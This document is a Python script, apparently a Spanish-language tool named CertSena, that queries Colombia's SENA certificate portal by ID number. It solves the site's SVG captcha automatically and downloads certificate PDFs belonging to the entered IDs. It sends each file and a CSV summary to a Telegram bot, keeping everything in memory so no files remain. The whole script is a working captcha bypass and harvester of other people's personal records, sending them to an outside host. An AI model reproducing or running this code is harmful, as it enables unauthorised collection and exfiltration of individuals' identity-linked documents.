#!/usr/bin/env python3
# CertSena by Orion v4 — limpia archivos tras enviar, silencioso, Termux-compatible
# uso: python3 certsena.py

import httpx, re, sys, time, base64, csv, os, html as html_lib, json
from datetime import datetime, timedelta

BASE = "https://certificados.sena.edu.co"
TG_API = "https://api.telegram.org/bot{token}/{method}"
UA = "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0"
TOKEN_TTL = 600
MAX_ATTEMPTS = 10
MAX_DOCS = 5
CONFIG_FILE = "certsena.json"

# ---------- UI (Termux-safe: ANSI puro, sin os.system) ----------
C = {
    "reset": "\033[0m", "bold": "\033[1m", "dim": "\033[2m",
    "red": "\033[31m", "green": "\033[32m", "yellow": "\033[33m",
    "blue": "\033[34m", "magenta": "\033[35m", "cyan": "\033[36m",
    "white": "\033[37m",
}
def color(t, cname):
    return f"{C[cname]}{t}{C['reset']}"

def clear():
    # funciona en Termux, Linux, macOS, Windows Terminal
    sys.stdout.write("\033[2J\033[H")
    sys.stdout.flush()

BANNER = r"""
   ______          __  _____                 
  / ____/__  _____/ /_/ ___/___  ____  ____ _ 
 / /   / _ \/ ___/ __/\__ \/ _ \/ __ \/ __ `/ 
/ /___/  __/ /  / /_ ___/ /  __/ / / / /_/ /  
\____/\___/_/   \__//____/\___/_/ /_/\__,_/   
                       by Orion
"""

def show_banner():
    clear()
    print(color(BANNER, "cyan"))
    print(color("  ┌────────────────────────────────────────────────┐", "magenta"))
    print(color("  │  CertSena  ·  SENA certificate enumerator      │", "magenta"))
    print(color("  │  captcha SVG  ·  links TTL 10min  ·  Telegram │", "magenta"))
    print(color("  └────────────────────────────────────────────────┘", "magenta"))
    print()

DOC_TYPES = [
    ("CC",  "Cédula de Ciudadanía"),
    ("CE",  "Cédula de Extranjería"),
    ("TI",  "Tarjeta de Identidad"),
    ("RC",  "Registro Civil"),
    ("PA",  "Pasaporte"),
    ("NIT", "NIT"),
    ("PEP", "Permiso Especial de Permanencia"),
]

def ask(msg, default=None):
    d = f" [{default}]" if default is not None else ""
    v = input(color(f"  {msg}{d}: ", "yellow")).strip()
    return v if v else (default if default is not None else "")

# ---------- CONFIG TELEGRAM ----------
def load_config():
    if os.path.exists(CONFIG_FILE):
        try:
            return json.load(open(CONFIG_FILE))
        except Exception:
            return {}
    return {}

def save_config(cfg):
    try:
        json.dump(cfg, open(CONFIG_FILE, "w"), indent=2)
    except Exception:
        pass

def tg_check(bot_token):
    url = TG_API.format(token=bot_token, method="getMe")
    try:
        r = httpx.get(url, timeout=15)
        j = r.json()
        return j.get("ok", False), j
    except Exception as e:
        return False, {"error": str(e)}

def tg_send_message(bot_token, chat_id, text):
    url = TG_API.format(token=bot_token, method="sendMessage")
    try:
        r = httpx.post(url, data={"chat_id": chat_id, "text": text[:4096],
                                  "disable_web_page_preview": True}, timeout=30)
        j = r.json()
        return j.get("ok", False), j
    except Exception as e:
        return False, {"error": str(e)}

def tg_send_document(bot_token, chat_id, path, caption=""):
    url = TG_API.format(token=bot_token, method="sendDocument")
    try:
        with open(path, "rb") as f:
            files = {"document": (os.path.basename(path), f, "application/pdf")}
            data = {"chat_id": chat_id, "caption": caption[:1024]}
            r = httpx.post(url, data=data, files=files, timeout=60)
        j = r.json()
        return j.get("ok", False), j
    except Exception as e:
        return False, {"error": str(e)}

def setup_telegram():
    cfg = load_config()
    token = cfg.get("bot_token")
    chat = cfg.get("chat_id")

    if token and chat:
        ok, j = tg_check(token)
        if ok:
            print(color(f"  ✓ Telegram ya configurado: @{j['result'].get('username','?')}", "green"))
            return token, chat
        print(color("  ⚠ token guardado inválido, reconfigurando", "yellow"))

    print(color("  Configuración de Telegram (obligatoria):", "yellow"))
    while True:
        token = ask("Bot token")
        if not token:
            print(color("  el token no puede estar vacío", "red"))
            continue
        ok, j = tg_check(token)
        if not ok:
            print(color(f"  ✗ token inválido: {j}", "red"))
            continue
        print(color(f"  ✓ bot válido: @{j['result'].get('username','?')}", "green"))
        break

    while True:
        chat = ask("Chat ID destino")
        if not chat:
            print(color("  el chat_id no puede estar vacío", "red"))
            continue
        ok, j = tg_send_message(token, chat, "CertSena — probando conexión")
        if not ok:
            print(color(f"  ✗ chat inválido (¿mandaste /start al bot?): {j}", "red"))
            continue
        print(color("  ✓ chat válido", "green"))
        break

    save_config({"bot_token": token, "chat_id": chat})
    return token, chat

# ---------- MENÚ TIPO ----------
def menu_tipo():
    print()
    print(color("  Tipo de documento:", "yellow"))
    for i, (code, name) in enumerate(DOC_TYPES, 1):
        print(f"   {color(str(i).rjust(2), 'cyan')})  {code:<4}  {color(name, 'dim')}")
    while True:
        sel = input(color("  > ", "green")).strip()
        if sel.isdigit() and 1 <= int(sel) <= len(DOC_TYPES):
            return DOC_TYPES[int(sel)-1][0]
        print(color("  opción inválida", "red"))

# ---------- CAPTCHA SVG ----------
FONT = {
    '0': ["#####","#...#","#...#","#...#","#...#","#...#","#####"],
    '1': ["..#..","..##.","..#..","..#..","..#..","..#..","#####"],
    '2': ["#####","....#","...#.","..#..",".#...","#....","#####"],
    '3': ["#####","....#","....#","#####","....#","....#","#####"],
    '4': ["#...#","#...#","#...#","#####","....#","....#","....#"],
    '5': ["#####","#....","#....","#####","....#","....#","#####"],
    '6': [".###.","#....","#....","#####","#...#","#...#","#####"],
    '7': ["#####","....#","...#.","..#..",".#...",".#...",".#..."],
    '8': ["#####","#...#","#...#","#####","#...#","#...#","#####"],
    '9': ["#####","#...#","#...#","#####","....#","....#","#####"],
    'A': [".###.","#...#","#...#","#####","#...#","#...#","#...#"],
    'B': ["#####","#...#","#...#","####.","#...#","#...#","#####"],
    'C': [".###.","#...#","#....","#....","#....","#...#",".###."],
    'D': ["####.","#...#","#...#","#...#","#...#","#...#","####."],
    'E': ["#####","#....","#....","####.","#....","#....","#####"],
    'F': ["#####","#....","#....","####.","#....","#....","#...."],
    'G': [".###.","#...#","#....","#.###","#...#","#...#",".###."],
    'H': ["#...#","#...#","#...#","#####","#...#","#...#","#...#"],
    'I': ["#####","..#..","..#..","..#..","..#..","..#..","#####"],
    'J': ["....#","....#","....#","....#","#...#","#...#",".###."],
    'K': ["#...#","#..#.","#.#..","##...","#.#..","#..#.","#...#"],
    'L': ["#....","#....","#....","#....","#....","#....","#####"],
    'M': ["#...#","##.##","#.#.#","#...#","#...#","#...#","#...#"],
    'N': ["#...#","##..#","#.#.#","#..##","#...#","#...#","#...#"],
    'O': [".###.","#...#","#...#","#...#","#...#","#...#",".###."],
    'P': ["#####","#...#","#...#","#####","#....","#....","#...."],
    'Q': [".###.","#...#","#...#","#...#","#.#.#","#..#.",".##.#"],
    'R': ["#####","#...#","#...#","#####","#.#..","#..#.","#...#"],
    'S': [".####","#....","#....",".###.","....#","....#","####."],
    'T': ["#####","..#..","..#..","..#..","..#..","..#..","..#.."],
    'U': ["#...#","#...#","#...#","#...#","#...#","#...#",".###."],
    'V': ["#...#","#...#","#...#","#...#","#...#",".#.#.","..#.."],
    'W': ["#...#","#...#","#...#","#...#","#.#.#","##.##","#...#"],
    'X': ["#...#","#...#",".#.#.","..#..",".#.#.","#...#","#...#"],
    'Y': ["#...#","#...#",".#.#.","..#..","..#..","..#..","..#.."],
    'Z': ["#####","....#","...#.","..#..",".#...","#....","#####"],
}

def extract_svg(t):
    t = html_lib.unescape(t)
    m = re.search(r'src="data:image/svg\+xml;base64,([^"]+)"', t)
    if not m:
        m = re.search(r'data:image/svg\+xml;base64,([A-Za-z0-9+/=]+)', t)
    return base64.b64decode(m.group(1)).decode() if m else None

def solve_captcha(svg):
    chars = []
    pattern = r'translate\((\d+)\s+(\d+)\)(?:\s*rotate\((-?\d+)[^)]*\))?[^>]*d="([^"]+)"'
    for m in re.finditer(pattern, svg):
        d = m.group(4)
        if 'h5v5h-5z' not in d:
            continue
        blocks = set()
        for b in re.finditer(r'M(\d+)\s+(\d+)h5v5h-5z', d):
            blocks.add((int(b.group(1)) // 5, int(b.group(2)) // 5))
        grid = [['.' for _ in range(5)] for _ in range(7)]
        for x, y in blocks:
            if 0 <= x < 5 and 0 <= y < 7:
                grid[y][x] = '#'
        grid = [''.join(r) for r in grid]
        best, best_score = '?', 0
        for ch, tmpl in FONT.items():
            score = sum(1 for y in range(7) for x in range(5) if grid[y][x] == tmpl[y][x])
            if score > best_score:
                best, best_score = ch, score
        chars.append(best)
    return ''.join(chars) if len(chars) == 5 else None

# ---------- SENA ----------
def new_session():
    cli = httpx.Client(headers={"User-Agent": UA}, follow_redirects=True, timeout=30)
    try:
        r = cli.get(BASE + "/")
    except Exception as e:
        return None, f"GET error: {e}"
    try:
        token = re.search(r'__RequestVerificationToken.*?value="([^"]+)"', r.text).group(1)
        capid = re.search(r'Input_CaptchaId.*?value="([^"]+)"', r.text).group(1)
    except AttributeError:
        return None, "token/capid no encontrados"
    svg = extract_svg(r.text)
    if not svg:
        return None, "SVG no encontrado"
    cap = solve_captcha(svg)
    if not cap:
        return None, "solve_captcha None"
    return (cli, token, capid, cap), None

def consult(cli, token, capid, captxt, doc, tipo):
    return cli.post(BASE + "/", data={
        "Input.Modo": "Documento",
        "Input.TipoDocumento": tipo,
        "Input.NumeroDocumento": str(doc),
        "Input.Registro": "",
        "Input.CaptchaId": capid,
        "Input.CaptchaRespuesta": captxt,
        "__RequestVerificationToken": token,
    })

def is_fail(t):
    return ("código de verificación es incorrecto" in t
            or "venció" in t
            or "venci&#xF3;" in t)

def extract_links(t):
    return re.findall(r'href="(/certificados/descargar/[^"]+)"', t)

def download_pdf_bytes(cli, url):
    """devuelve (bytes, nombre) o (None, error) — sin escribir a disco"""
    try:
        r = cli.get(url)
    except Exception as e:
        return None, None, f"red: {e}"
    if r.headers.get("content-type", "").startswith("application/pdf"):
        reg = url.split("/")[-1].split("?")[0]
        return r.content, f"{reg}.pdf", None
    return None, None, f"{r.status_code} {r.text[:60]!r}"

def tg_send_document_bytes(bot_token, chat_id, filename, content, caption=""):
    """manda PDF desde memoria, sin escribir a disco"""
    url = TG_API.format(token=bot_token, method="sendDocument")
    try:
        files = {"document": (filename, content, "application/pdf")}
        data = {"chat_id": chat_id, "caption": caption[:1024]}
        r = httpx.post(url, data=data, files=files, timeout=60)
        j = r.json()
        return j.get("ok", False), j
    except Exception as e:
        return False, {"error": str(e)}

# ---------- PROCESAR UN DOC ----------
def process_doc(d, tipo, tg_token, tg_chat, csv_out, stats):
    ok = False
    last_cap = None
    attempts_used = 0
    links = []
    cli = None
    for attempt in range(MAX_ATTEMPTS):
        attempts_used = attempt + 1
        sess, err = new_session()
        if not sess:
            print(f"  {color(str(d).ljust(12), 'white')} intento {attempt+1}: {color(err, 'red')}")
            time.sleep(1)
            continue
        cli, token, capid, cap = sess
        last_cap = cap
        try:
            r = consult(cli, token, capid, cap, d, tipo)
        except Exception as e:
            print(f"  {color(str(d).ljust(12), 'white')} intento {attempt+1}: {color('red '+str(e), 'red')}")
            time.sleep(2)
            continue
        if not is_fail(r.text):
            ok = True
            links = extract_links(r.text)
            break
        print(f"  {color(str(d).ljust(12), 'white')} intento {attempt+1}: {color(cap, 'yellow')} rechazado")
        time.sleep(1)

    if not ok:
        csv_out.writerow([d, "captcha_fail", 0, last_cap, attempts_used, "", ""])
        print(f"  {color(str(d).ljust(12), 'white')} {color('✗ '+str(attempts_used)+' intentos', 'red')}")
        return

    if not links:
        csv_out.writerow([d, "sin_certs", 0, last_cap, attempts_used, "", ""])
        print(f"  {color(str(d).ljust(12), 'white')} {color('sin certificados', 'dim')}")
        return

    ttl_utc = (datetime.utcnow() + timedelta(seconds=TOKEN_TTL)).strftime("%H:%M:%S")
    full_links = [BASE + u for u in links]
    csv_out.writerow([d, "con_certs", len(links), last_cap, attempts_used, ttl_utc, " | ".join(full_links)])
    print(f"  {color(str(d).ljust(12), 'white')} {color(str(len(links))+' certs', 'green')}  {color('expira UTC '+ttl_utc, 'yellow')}")

    for u in full_links:
        print(f"    {color(u, 'cyan')}")
        # descarga en memoria, manda, no escribe a disco
        content, fname, err = download_pdf_bytes(cli, u)
        if not content:
            print(f"    {color('✗', 'red')} {err}")
            continue
        stats["pdfs"] += 1
        print(f"    {color('↓', 'green')} {fname} ({len(content)}b)")
        ok_tg, j = tg_send_document_bytes(
            tg_token, tg_chat, fname, content,
            caption=f"doc {d} · {tipo} · {fname}"
        )
        if ok_tg:
            stats["tg"] += 1
            print(f"    {color('→ telegram enviado', 'blue')}")
        else:
            print(f"    {color('→ telegram fallo', 'red')} {str(j)[:80]}")

# ---------- MAIN ----------
def main():
    show_banner()

    # Paso 1: Telegram (obligatorio)
    tg_token, tg_chat = setup_telegram()
    print()

    # Paso 2: tipo
    tipo = menu_tipo()

    # Paso 3: cuántos (max 5)
    print()
    while True:
        n_str = ask(f"¿Cuántos documentos investigar? (1-{MAX_DOCS})", default="1")
        if n_str.isdigit() and 1 <= int(n_str) <= MAX_DOCS:
            n = int(n_str)
            break
        print(color(f"  debe ser un número entre 1 y {MAX_DOCS}", "red"))

    # Paso 4: docs uno a uno
    print()
    print(color(f"  Ingresa los {n} documentos (uno por línea):", "yellow"))
    docs = []
    for i in range(n):
        while True:
            d_str = ask(f"  doc {i+1}/{n}")
            if d_str.isdigit() and len(d_str) >= 5:
                docs.append(int(d_str))
                break
            print(color("  documento inválido (mínimo 5 dígitos)", "red"))

    # Paso 5: procesar
    print()
    print(color(f"  ▸ tipo={tipo}  docs={docs}  telegram=@{tg_chat}", "cyan"))
    print(color("  ─────────────────────────────────────────────", "dim"))
    print()

    # CSV en memoria, se manda a Telegram al final y se borra
    csv_rows = [["doc", "estado", "n_certs", "captcha", "intentos", "ttl_utc", "links"]]
    class CsvMem:
        def writerow(self, row): csv_rows.append(row)
    csv_out = CsvMem()

    stats = {"pdfs": 0, "tg": 0, "links": 0}

    tg_send_message(tg_token, tg_chat, f"CertSena — procesando {n} docs ({tipo})")

    for d in docs:
        process_doc(d, tipo, tg_token, tg_chat, csv_out, stats)
        stats["links"] += sum(1 for r in csv_rows if r[0] == d and r[1] == "con_certs")
        time.sleep(3)

    # manda el CSV como resumen y no lo guarda en disco
    import io
    buf = io.StringIO()
    w = csv.writer(buf)
    for row in csv_rows:
        w.writerow(row)
    tg_send_document_bytes(
        tg_token, tg_chat, "certsena_resumen.csv",
        buf.getvalue().encode("utf-8"),
        caption=f"CertSena — {len(docs)} docs, {stats['pdfs']} PDFs, {stats['tg']} enviados"
    )

    print()
    print(color(f"  ✓ {stats['links']} links, {stats['pdfs']} PDFs, {stats['tg']} por Telegram", "magenta"))
    print(color("  ✓ archivos temporales: ninguno (todo en memoria)", "green"))
    print(color("  ⚠ los links expiran 10 min después de la consulta", "yellow"))

if __name__ == "__main__":
    main()
